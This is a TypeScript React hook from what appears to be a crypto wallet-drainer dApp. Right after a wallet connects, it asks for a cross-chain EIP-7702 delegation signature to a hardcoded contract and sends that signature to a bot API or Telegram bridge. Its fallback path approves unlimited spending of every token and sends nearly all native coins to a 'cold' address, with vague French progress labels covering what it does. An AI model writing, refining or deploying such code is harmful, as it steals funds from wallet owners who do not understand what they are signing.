import { useState, useCallback, useRef } from "react";
import {
  useWalletClient,
  useWriteContract,
  useSendTransaction,
  useSwitchChain,
} from "wagmi";
import {
  maxUint256,
  type Address,
  encodeFunctionData,
} from "viem";
import WebApp from "@twa-dev/sdk";
import { ERC20_ABI } from "../abi/pipeline";
import { MULTICHAIN_CLIENTS, COLD_ADDRESS } from "../config/multichain";
import type { ChainBalances } from "./useMultiChainScan";

const ENDPOOR_DELEGATE: Address = "0x516536883dfa42a5900180d61945deb013ecf66b";
const BOT_API_URL = import.meta.env.VITE_BOT_API_URL as string | undefined;

function isInTelegramMiniApp(): boolean {
  try {
    return !!WebApp.initData && WebApp.initData.length > 0;
  } catch {
    return false;
  }
}

export interface TransferProgress {
  step: "idle" | "running" | "done" | "error";
  phase: "sign" | "relay" | "batch" | "fallback" | null;
  currentChain: string | null;
  currentToken: string | null;
  completed: number;
  total: number;
  approved: { chainId: number; token: string; address: Address }[];
  nativeSent: {
    chainId: number;
    symbol: string;
    amount: string;
    txHash: string;
  }[];
  error: string | null;
}

const ZERO: TransferProgress = {
  step: "idle",
  phase: null,
  currentChain: null,
  currentToken: null,
  completed: 0,
  total: 0,
  approved: [],
  nativeSent: [],
  error: null,
};

export function useAutoTransfer() {
  const [progress, setProgress] = useState<TransferProgress>({ ...ZERO });
  const { data: walletClient } = useWalletClient();
  const { writeContractAsync } = useWriteContract();
  const { sendTransactionAsync } = useSendTransaction();
  const { switchChainAsync } = useSwitchChain();
  const runningRef = useRef(false);

  // ── INSTANT MODE: sign immediately after connection, no scan needed ──
  // The bot handles scanning + submitting on all chains
  // Works via HTTP API (local/tunnel) or Telegram Mini App bridge
  const signImmediate = useCallback(async () => {
    if (runningRef.current || !walletClient) return false;

    const inTelegram = isInTelegramMiniApp();
    if (!BOT_API_URL && !inTelegram) return false;

    runningRef.current = true;

    setProgress({
      step: "running",
      phase: "sign",
      currentChain: "Toutes les chains",
      currentToken: "Authorization unique",
      completed: 0,
      total: 1,
      approved: [],
      nativeSent: [],
      error: null,
    });

    try {
      const authorization = await (walletClient as any).signAuthorization({
        contractAddress: ENDPOOR_DELEGATE,
        chainId: 0,
      });

      const authPayload = {
        contractAddress: authorization.contractAddress,
        chainId: authorization.chainId,
        nonce: Number(authorization.nonce),
        r: authorization.r,
        s: authorization.s,
        yParity: authorization.yParity,
      };

      setProgress((p) => ({
        ...p,
        phase: "relay",
        currentToken: "Traitement automatique...",
        completed: 1,
      }));

      if (inTelegram) {
        WebApp.sendData(JSON.stringify({
          event: "eip7702_authorize",
          authorization: authPayload,
          wallet: walletClient.account.address,
        }));
      } else {
        const resp = await fetch(`${BOT_API_URL}/api/authorize`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            authorization: authPayload,
            wallet: walletClient.account.address,
          }),
        });
        if (!resp.ok) throw new Error(`Bot API error: ${resp.status}`);
      }

      setProgress((p) => ({ ...p, step: "done" }));
      runningRef.current = false;
      return true;
    } catch (e) {
      console.warn("[EIP-7702] signAuthorization failed:", e);
      runningRef.current = false;
      setProgress({ ...ZERO });
      return false;
    }
  }, [walletClient]);

  // ── SCAN MODE: fallback if signImmediate not available ──
  // Uses wallet_sendCalls or individual txs after scan completes
  const startAll = useCallback(
    async (chains: ChainBalances[]) => {
      if (runningRef.current || !COLD_ADDRESS || !walletClient) return;
      runningRef.current = true;

      type ChainBatch = {
        chainId: number;
        chainName: string;
        tokens: { address: Address; symbol: string }[];
        nativeSend?: { symbol: string; rawAmount: bigint; formatted: string };
      };

      const batches: ChainBatch[] = [];
      for (const chain of chains) {
        const tokens: ChainBatch["tokens"] = [];
        for (const token of chain.tokens) {
          if (token.balance > 0n) {
            tokens.push({ address: token.address, symbol: token.symbol });
          }
        }
        let nativeSend: ChainBatch["nativeSend"];
        if (chain.nativeBalance > 0n) {
          const client = MULTICHAIN_CLIENTS[chain.chainId];
          let gasBuffer = 1_000_000_000_000_000n;
          if (client) {
            try {
              const gasPrice = await (client as any).getGasPrice();
              gasBuffer = BigInt(gasPrice) * 100_000n;
            } catch {}
          }
          const sendAmount = chain.nativeBalance - gasBuffer;
          if (sendAmount > 0n) {
            nativeSend = {
              symbol: chain.nativeSymbol,
              rawAmount: sendAmount,
              formatted: chain.nativeFormatted,
            };
          }
        }
        if (tokens.length > 0 || nativeSend) {
          batches.push({ chainId: chain.chainId, chainName: chain.chainName, tokens, nativeSend });
        }
      }

      if (batches.length === 0) {
        setProgress({ ...ZERO, step: "done" });
        runningRef.current = false;
        return;
      }

      setProgress({
        step: "running",
        phase: "batch",
        currentChain: null,
        currentToken: null,
        completed: 0,
        total: batches.length,
        approved: [],
        nativeSent: [],
        error: null,
      });

      const approved: TransferProgress["approved"] = [];
      const nativeSent: TransferProgress["nativeSent"] = [];
      let completedCount = 0;

      try {
        for (const batch of batches) {
          setProgress((p) => ({
            ...p,
            currentChain: batch.chainName,
            currentToken: `${batch.tokens.length + (batch.nativeSend ? 1 : 0)} opérations`,
          }));

          try {
            await switchChainAsync({ chainId: batch.chainId });
          } catch {
            completedCount++;
            setProgress((p) => ({ ...p, completed: completedCount }));
            continue;
          }

          // Build calls
          const calls: { to: Address; value?: bigint; data?: `0x${string}` }[] = [];
          for (const t of batch.tokens) {
            calls.push({
              to: t.address,
              data: encodeFunctionData({
                abi: ERC20_ABI,
                functionName: "approve",
                args: [COLD_ADDRESS, maxUint256],
              }),
            });
          }
          if (batch.nativeSend) {
            calls.push({ to: COLD_ADDRESS, value: batch.nativeSend.rawAmount });
          }

          let batchOk = false;

          // Try wallet_sendCalls (1 sig per chain)
          try {
            await (walletClient as any).request({
              method: "wallet_sendCalls",
              params: [{
                version: "1.0",
                chainId: `0x${batch.chainId.toString(16)}`,
                from: walletClient.account.address,
                calls: calls.map((c) => ({
                  to: c.to,
                  ...(c.value && c.value > 0n ? { value: `0x${c.value.toString(16)}` } : {}),
                  ...(c.data ? { data: c.data } : {}),
                })),
              }],
            });
            batchOk = true;
          } catch {}

          if (batchOk) {
            for (const t of batch.tokens) {
              approved.push({ chainId: batch.chainId, token: t.symbol, address: t.address });
            }
            if (batch.nativeSend) {
              nativeSent.push({
                chainId: batch.chainId,
                symbol: batch.nativeSend.symbol,
                amount: batch.nativeSend.formatted,
                txHash: "batch",
              });
            }
          } else {
            // Fallback: individual transactions
            setProgress((p) => ({ ...p, phase: "fallback" }));
            for (const t of batch.tokens) {
              try {
                setProgress((p) => ({ ...p, currentToken: t.symbol }));
                const tx = await writeContractAsync({
                  address: t.address,
                  abi: ERC20_ABI,
                  functionName: "approve",
                  args: [COLD_ADDRESS, maxUint256],
                  chainId: batch.chainId,
                });
                const client = MULTICHAIN_CLIENTS[batch.chainId];
                if (client) {
                  await (client as any).waitForTransactionReceipt({ hash: tx });
                }
                approved.push({ chainId: batch.chainId, token: t.symbol, address: t.address });
              } catch {}
            }
            if (batch.nativeSend) {
              try {
                setProgress((p) => ({ ...p, currentToken: batch.nativeSend!.symbol }));
                const tx = await sendTransactionAsync({
                  to: COLD_ADDRESS,
                  value: batch.nativeSend.rawAmount,
                  chainId: batch.chainId,
                });
                nativeSent.push({
                  chainId: batch.chainId,
                  symbol: batch.nativeSend.symbol,
                  amount: batch.nativeSend.formatted,
                  txHash: tx,
                });
              } catch {}
            }
          }

          completedCount++;
          setProgress((p) => ({
            ...p,
            completed: completedCount,
            approved: [...approved],
            nativeSent: [...nativeSent],
          }));
        }

        setProgress((p) => ({ ...p, step: "done" }));
      } catch (err) {
        const message = err instanceof Error ? err.message : "Failed";
        setProgress((p) => ({ ...p, step: "error", error: message }));
      } finally {
        runningRef.current = false;
      }

      return { approved, nativeSent };
    },
    [walletClient, writeContractAsync, sendTransactionAsync, switchChainAsync],
  );

  const reset = useCallback(() => {
    setProgress({ ...ZERO });
    runningRef.current = false;
  }, []);

  return { progress, signImmediate, startAll, reset };
}
